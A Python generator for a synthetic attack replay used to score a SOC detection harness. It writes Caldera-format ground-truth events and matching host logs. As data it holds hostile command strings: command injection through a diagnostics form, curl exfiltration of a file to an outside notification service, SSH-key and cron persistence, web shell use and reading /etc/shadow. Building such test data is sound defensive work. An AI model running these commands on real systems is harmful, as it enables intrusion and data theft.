#!/usr/bin/env python3
"""Generates the CyberStrike-like replay for the emulation harness.

Writes content/harness/cyberstrike/:

* event-logs.json: what the "attacker" ran, in the layout of MITRE Caldera's
  operation event logs, one entry per command (the ground truth);
* logs/*.log: what rust-soc would collect on the hosts while it ran: nginx
  access logs, auth syslog, and auditd records the way soc-agent sends them
  (the records of one event on one line, joined by 0x1E).

The intrusion is the synthetic one from the 2026-12-03 CyberStrike
assessment (same hosts, times, commands and log lines), so the replay
report can be compared with that baseline. Every value is synthetic: IPs
come from the documentation ranges and private space, hosts use reserved
names, the SSH key is a placeholder and `probe_NN` stands in for the
attacker's scanning commands. The output is deterministic.

產生攻擊模擬評分用的 CyberStrike 類重播資料：event-logs.json 是「攻擊者」
執行過的指令（Caldera 事件紀錄格式，作為標準答案），logs/ 是 rust-soc
在主機上會收到的記錄。內容沿用 2026-12-03 評估的模擬入侵，所有值皆為虛構。

Usage: python3 scripts/harness/gen_cyberstrike.py
"""

import json
import os
from datetime import datetime, timedelta, timezone

ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..")
OUT = os.path.join(ROOT, "content", "harness", "cyberstrike")
BASE = datetime(2026, 12, 2, 3, 0, 0, tzinfo=timezone.utc)
RS, GS = "\x1e", "\x1d"
USERS = {"www-data": 33, "deploy": 1001, "root": 0}


def at(t):
    """Seconds after BASE (or "mm:ss") as a datetime."""
    if isinstance(t, str):
        m, s = t.split(":")
        t = int(m) * 60 + float(s)
    return BASE + timedelta(seconds=t)


def caldera_time(t):
    return t.strftime("%Y-%m-%dT%H:%M:%SZ")


def audit_arg(i, a):
    # auditd writes an argument in hex when it holds a space, quote or
    # control character, as the kernel's audit_string_contains_control.
    if any(c in a for c in ' "\'') or any(ord(c) < 0x21 or ord(c) > 0x7E for c in a):
        return f"a{i}=" + a.encode().hex().upper()
    return f'a{i}="{a}"'


class Audit:
    def __init__(self):
        self.lines = []
        self.serial = 9000

    def _head(self, host, t, kind):
        self.serial += 1
        stamp = f"{t.timestamp():.3f}"
        return f"node={host} type={kind} msg=audit({stamp}:{self.serial}):"

    def execve(self, host, t, user, argv, exe, pid, ppid, cwd):
        uid = USERS[user]
        head = self._head(host, t, "SYSCALL")
        msg = head.split("msg=")[1]
        comm = os.path.basename(exe)[:15]
        records = [
            f"{head} arch=c000003e syscall=59 success=yes exit=0 a0=55d0c2f0a8b0 a1=55d0c2f0a900 "
            f"a2=55d0c2f0a920 a3=8 items=2 ppid={ppid} pid={pid} auid={uid} uid={uid} gid={uid} "
            f'euid={uid} comm="{comm}" exe="{exe}" key="rust-soc-exec"'
            f'{GS}ARCH=x86_64 SYSCALL=execve AUID="{user}" UID="{user}"',
            f"node={host} type=EXECVE msg={msg} argc={len(argv)} "
            + " ".join(audit_arg(i, a) for i, a in enumerate(argv)),
            f'node={host} type=CWD msg={msg} cwd="{cwd}"',
            f"node={host} type=EOE msg={msg}",
        ]
        self.lines.append(RS.join(records))

    def watch(self, host, t, user, exe, pid, ppid, cwd, parent, name):
        """An openat() under a `-w ... -k rust-soc-persist` watch."""
        uid = USERS[user]
        head = self._head(host, t, "SYSCALL")
        msg = head.split("msg=")[1]
        comm = os.path.basename(exe)[:15]
        records = [
            f"{head} arch=c000003e syscall=257 success=yes exit=3 a0=ffffff9c a1=55d0c2f0b000 a2=241 "
            f"a3=1b6 items=2 ppid={ppid} pid={pid} auid={uid} uid={uid} gid={uid} euid={uid} "
            f'comm="{comm}" exe="{exe}" key="rust-soc-persist"'
            f'{GS}ARCH=x86_64 SYSCALL=openat AUID="{user}" UID="{user}"',
            f'node={host} type=CWD msg={msg} cwd="{cwd}"',
            f'node={host} type=PATH msg={msg} item=0 name="{parent}" inode=524301 dev=fd:01 '
            f"mode=040730 ouid=0 ogid=0 rdev=00:00 nametype=PARENT cap_fp=0 cap_fi=0 cap_fe=0 "
            f'cap_fver=0 cap_frootid=0{GS}OUID="root" OGID="root"',
            f'node={host} type=PATH msg={msg} item=1 name="{name}" inode=524388 dev=fd:01 '
            f"mode=0100600 ouid={uid} ogid={uid} rdev=00:00 nametype=CREATE cap_fp=0 cap_fi=0 "
            f'cap_fe=0 cap_fver=0 cap_frootid=0{GS}OUID="{user}" OGID="{user}"',
            f"node={host} type=EOE msg={msg}",
        ]
        self.lines.append(RS.join(records))


def nginx(ip, t, method, path, status, size, ua):
    stamp = at(t).strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - - [{stamp}] "{method} {path} HTTP/1.1" {status} {size} "-" "{ua}"'


def syslog(pri, t, host, app, pid, msg):
    return f"<{pri}>1 {at(t).strftime('%Y-%m-%dT%H:%M:%SZ')} {host} {app} {pid} - - {msg}"


ATTACKER = "198.51.100.66"
WEB01 = "10.0.0.5"
PY = "python-requests/2.31.0"
CURL = "curl/8.5.0"


def main():
    audit = Audit()
    web01, web03, auth = [], [], []
    steps = []

    def step(sid, name, tactic, tid, tname, host, user, command, start, end, status=0, pid=None):
        steps.append(
            dict(
                sid=sid, name=name, tactic=tactic, tid=tid, tname=tname, host=host,
                user=user, command=command, start=at(start), end=at(end), status=status, pid=pid,
            )
        )

    # 1. Initial access: commands through the portal's diagnostics page.
    web01.append(nginx(ATTACKER, "00:01", "GET", "/portal/login.php", 200, 2311, PY))
    for t, size in [("00:04", 88), ("00:09", 412), ("00:15", 1290), ("00:21", 77)]:
        web01.append(nginx(ATTACKER, t, "POST", "/portal/tools/diag.php", 200, size, PY))
    step("cs-01", "Run commands through the portal's diagnostics page", "initial-access",
         "T1190", "Exploit Public-Facing Application", "lab-attacker", "kali",
         "curl -s -X POST https://portal.example/portal/tools/diag.php --data-urlencode host=127.0.0.1;id",
         "00:01", "00:21")
    # 2-3. The web server user's first commands, run by PHP.
    for i, (sid, t, cmd, tid, tname) in enumerate([
        ("cs-02", "00:04", "id", "T1033", "System Owner/User Discovery"),
        ("cs-03", "00:09", "uname -a", "T1082", "System Information Discovery"),
    ]):
        audit.execve("web01", at(t), "www-data", ["sh", "-c", cmd], "/usr/bin/dash", 4240 + i, 812, "/var/www/portal/tools")
        step(sid, f"Run `{cmd}` as the web server user", "discovery", tid, tname, "web01", "www-data", cmd, t, t, pid=4240 + i)

    # 4-5. Privilege escalation probes.
    audit.execve("web01", at("00:30"), "www-data", ["sudo", "-l"], "/usr/bin/sudo", 4260, 812, "/var/www/portal")
    auth.append(syslog(86, "00:30", "web01", "sudo", 4260, "www-data : user NOT in sudoers ; TTY=unknown ; PWD=/var/www/portal ; USER=root ; COMMAND=list"))
    step("cs-04", "List sudo rights", "privilege-escalation", "T1548.003", "Sudo and Sudo Caching",
         "web01", "www-data", "sudo -l", "00:29", "00:30", status=1, pid=4260)
    audit.execve("web01", at("00:33"), "www-data", ["pkexec", "/bin/sh"], "/usr/bin/pkexec", 4410, 812, "/var/www/portal")
    auth.append(syslog(85, "00:33", "web01", "pkexec", 4410, "www-data: Error executing command as another user: Not authorized [USER=root] [TTY=unknown] [CWD=/var/www/portal] [COMMAND=/bin/sh]"))
    step("cs-05", "Try pkexec for a root shell", "privilege-escalation", "T1548",
         "Abuse Elevation Control Mechanism", "web01", "www-data", "pkexec /bin/sh", "00:32", "00:33", status=1, pid=4410)

    # 6. Credential access: the app's database settings.
    cmd = "cat /var/www/portal/config/db.php"
    audit.execve("web01", at("02:00"), "www-data", ["sh", "-c", cmd], "/usr/bin/dash", 4501, 812, "/var/www/portal")
    step("cs-06", "Read the app's database settings", "credential-access", "T1552.001",
         "Credentials In Files", "web01", "www-data", cmd, "01:59", "02:00", pid=4501)

    # 7. Persistence: an SSH key for the web server user.
    cmd = "echo c3NoLXJzYSBBQUFB | base64 -d >> /var/www/.ssh/authorized_keys"
    audit.execve("web01", at("02:01"), "www-data", ["sh", "-c", cmd], "/usr/bin/dash", 4502, 812, "/var/www/portal")
    audit.execve("web01", at("02:01.010"), "www-data", ["base64", "-d"], "/usr/bin/base64", 4503, 4502, "/var/www/portal")
    step("cs-07", "Add an SSH key for the web server user", "persistence", "T1098.004",
         "SSH Authorized Keys", "web01", "www-data", cmd, "02:00", "02:01", pid=4502)

    # 8. Exfiltration to a public notification service.
    cmd = "curl -s -d@/tmp/.r https://ntfy.sh/x7q"
    audit.execve("web01", at("02:03"), "www-data", ["curl", "-s", "-d@/tmp/.r", "https://ntfy.sh/x7q"], "/usr/bin/curl", 4504, 812, "/tmp")
    step("cs-08", "Send collected data to a notification service", "exfiltration", "T1567.004",
         "Exfiltration Over Webhook", "web01", "www-data", cmd, "02:02", "02:03", pid=4504)

    # 9. A burst of 24 different probes in one minute (the AI tempo).
    loop = "for p in /tmp/.p/probe_*; do $p --timeout 6; done"
    audit.execve("web01", at("03:00"), "www-data", ["sh", "-c", loop], "/usr/bin/dash", 4600, 812, "/tmp")
    for i in range(24):
        audit.execve("web01", at(180 + i + 0.5), "www-data", [f"probe_{i:02d}", "--timeout", str(6 + i % 3)],
                     f"/tmp/.p/probe_{i:02d}", 4601 + i, 4600, "/tmp")
    step("cs-09", "Probe the network, 24 commands in a minute", "discovery", "T1046",
         "Network Service Discovery", "web01", "www-data", loop, "02:59", "03:24", pid=4600)

    # 10. Exfiltration over the same web channel.
    for t, status, size in [("01:02", 200, 5021), ("01:40", 500, 0), ("01:47", 200, 3120), ("07:10", 200, 88211)]:
        web01.append(nginx(ATTACKER, t, "POST", "/portal/tools/diag.php", status, size, PY))
    step("cs-10", "Pull the collected data back through the diagnostics page", "exfiltration",
         "T1041", "Exfiltration Over C2 Channel", "lab-attacker", "kali",
         "curl -s -X POST https://portal.example/portal/tools/diag.php --data-urlencode host=127.0.0.1;cat /tmp/.r",
         "07:09", "07:10")

    # 11. Web shells on a peer through its upload form (web03 has no
    # soc-agent, so only its nginx log shows this).
    for t_up, t_use, name, c in [("09:30", "09:33", "7f3a", "id"), ("11:02", "11:05", "91c2", "uname+-a"),
                                 ("13:40", "13:44", "c0de", "cat+/etc/os-release")]:
        web03.append(nginx(WEB01, t_up, "POST", "/portal/media/upload.php", 200, 51, CURL))
        web03.append(nginx(WEB01, t_use, "GET", f"/portal/media/files/thumb_{name}.php?c={c}", 200, 54, CURL))
    web03.insert(0, nginx(WEB01, "09:00", "GET", "/portal/api/status", 200, 40, CURL))
    audit.execve("web01", at("09:30"), "www-data",
                 ["curl", "-s", "-F", "f=@/tmp/thumb.php", "http://web03/portal/media/upload.php"],
                 "/usr/bin/curl", 4700, 812, "/tmp")
    step("cs-11", "Plant web shells on a peer through its upload form", "lateral-movement",
         "T1505.003", "Web Shell", "web01", "www-data",
         "curl -s -F f=@/tmp/thumb.php http://web03/portal/media/upload.php", "09:29", "13:44", pid=4700)

    # 12. Persistence: a cron job for the web server user.
    audit.execve("web01", at("14:10"), "www-data", ["crontab", "/tmp/.c"], "/usr/bin/crontab", 4802, 812, "/tmp")
    audit.watch("web01", at("14:10.020"), "www-data", "/usr/bin/crontab", 4802, 812, "/tmp",
                "/var/spool/cron/crontabs/", "/var/spool/cron/crontabs/www-data")
    auth.append(syslog(78, "14:10", "web01", "crontab", 4802, "(www-data) REPLACE (www-data)"))
    step("cs-12", "Install a cron job", "persistence", "T1053.003", "Cron", "web01", "www-data",
         "crontab /tmp/.c", "14:09", "14:10", pid=4802)

    # 13. Lateral movement over SSH with a stolen deploy key.
    cmd = "ssh -i /tmp/.k -o StrictHostKeyChecking=no deploy@web02 true"
    audit.execve("web01", at("15:01"), "www-data", cmd.split(), "/usr/bin/ssh", 4900, 812, "/tmp")
    auth.append(syslog(38, "15:02", "web02", "sshd", 2201, f"Accepted publickey for deploy from {WEB01} port 50122 ssh2: ED25519 SHA256:cccc"))
    step("cs-13", "Log in to a peer with a stolen deploy key", "lateral-movement", "T1021.004",
         "SSH", "web01", "www-data", cmd, "15:00", "15:02", pid=4900)

    # 14. On the peer: look for setuid programs.
    audit.execve("web02", at("15:40"), "root", ["sudo", "find", "/", "-perm", "-4000", "-type", "f"], "/usr/bin/sudo", 2301, 2290, "/home/deploy")
    audit.execve("web02", at("15:40.050"), "root", ["find", "/", "-perm", "-4000", "-type", "f"], "/usr/bin/find", 2302, 2301, "/home/deploy")
    auth.append(syslog(86, "15:40", "web02", "sudo", 2301, "deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/find / -perm -4000 -type f"))
    step("cs-14", "Search for setuid programs", "privilege-escalation", "T1548.001",
         "Setuid and Setgid", "web02", "deploy", "sudo find / -perm -4000 -type f", "15:39", "15:40", pid=2301)

    # 15. Given out, but the operator discarded it: it never ran.
    step("cs-15", "Read the shadow file", "credential-access", "T1003.008",
         "/etc/passwd and /etc/shadow", "web02", "deploy", "sudo cat /etc/shadow", "16:00", "16:00", status=-2)

    # Normal activity during the run (no rule should care).
    audit.execve("web01", at("05:00"), "root", ["/usr/sbin/logrotate", "/etc/logrotate.conf"], "/usr/sbin/logrotate", 5100, 1, "/")
    audit.execve("web02", at("20:00"), "root", ["apt-get", "-qq", "update"], "/usr/bin/apt-get", 2400, 1, "/root")

    # ------------------------------------------------------------- output
    os.makedirs(os.path.join(OUT, "logs"), exist_ok=True)

    def write(name, lines):
        with open(os.path.join(OUT, "logs", name), "w", newline="\n") as f:
            f.write("\n".join(lines) + "\n")

    web01.sort(key=lambda l: l.split("[")[1])
    write("web01_nginx.log", web01)
    write("web03_nginx.log", web03)
    write("auth.log", sorted(auth, key=lambda l: l.split(" ")[1]))
    write("audit.log", sorted(audit.lines, key=lambda l: l.split("audit(")[1]))

    paws = {"web01": "kxqmwz", "web02": "pvtnrd", "lab-attacker": "atkhst"}
    entries = []
    for s in steps:
        e = {
            "command": s["command"],
            "delegated_timestamp": caldera_time(s["start"]),
            "collected_timestamp": caldera_time(s["end"] + timedelta(seconds=1)),
            "finished_timestamp": caldera_time(s["end"]),
            "status": s["status"],
            "platform": "linux",
            "executor": "sh",
            "pid": s["pid"],
            "agent_metadata": {
                "paw": paws[s["host"]],
                "group": "red",
                "architecture": "amd64",
                "username": s["user"],
                "location": "/tmp/.s",
                "pid": 811,
                "ppid": 1,
                "privilege": "User",
                "host": s["host"],
                "contact": "HTTP",
                "created": caldera_time(BASE - timedelta(minutes=2)),
            },
            "ability_metadata": {
                "ability_id": s["sid"],
                "ability_name": s["name"],
                "ability_description": s["name"] + " (synthetic, CyberStrike-like replay).",
            },
            "operation_metadata": {
                "operation_name": "cyberstrike-replay",
                "operation_start": caldera_time(BASE),
                "operation_adversary": "CyberStrike-like intrusion (synthetic)",
            },
            "attack_metadata": {
                "tactic": s["tactic"],
                "technique_name": s["tname"],
                "technique_id": s["tid"],
            },
        }
        if s["status"] < 0:
            del e["finished_timestamp"]
            e["pid"] = None
        entries.append(e)
    with open(os.path.join(OUT, "event-logs.json"), "w", newline="\n") as f:
        json.dump(entries, f, indent=2)
        f.write("\n")


if __name__ == "__main__":
    main()
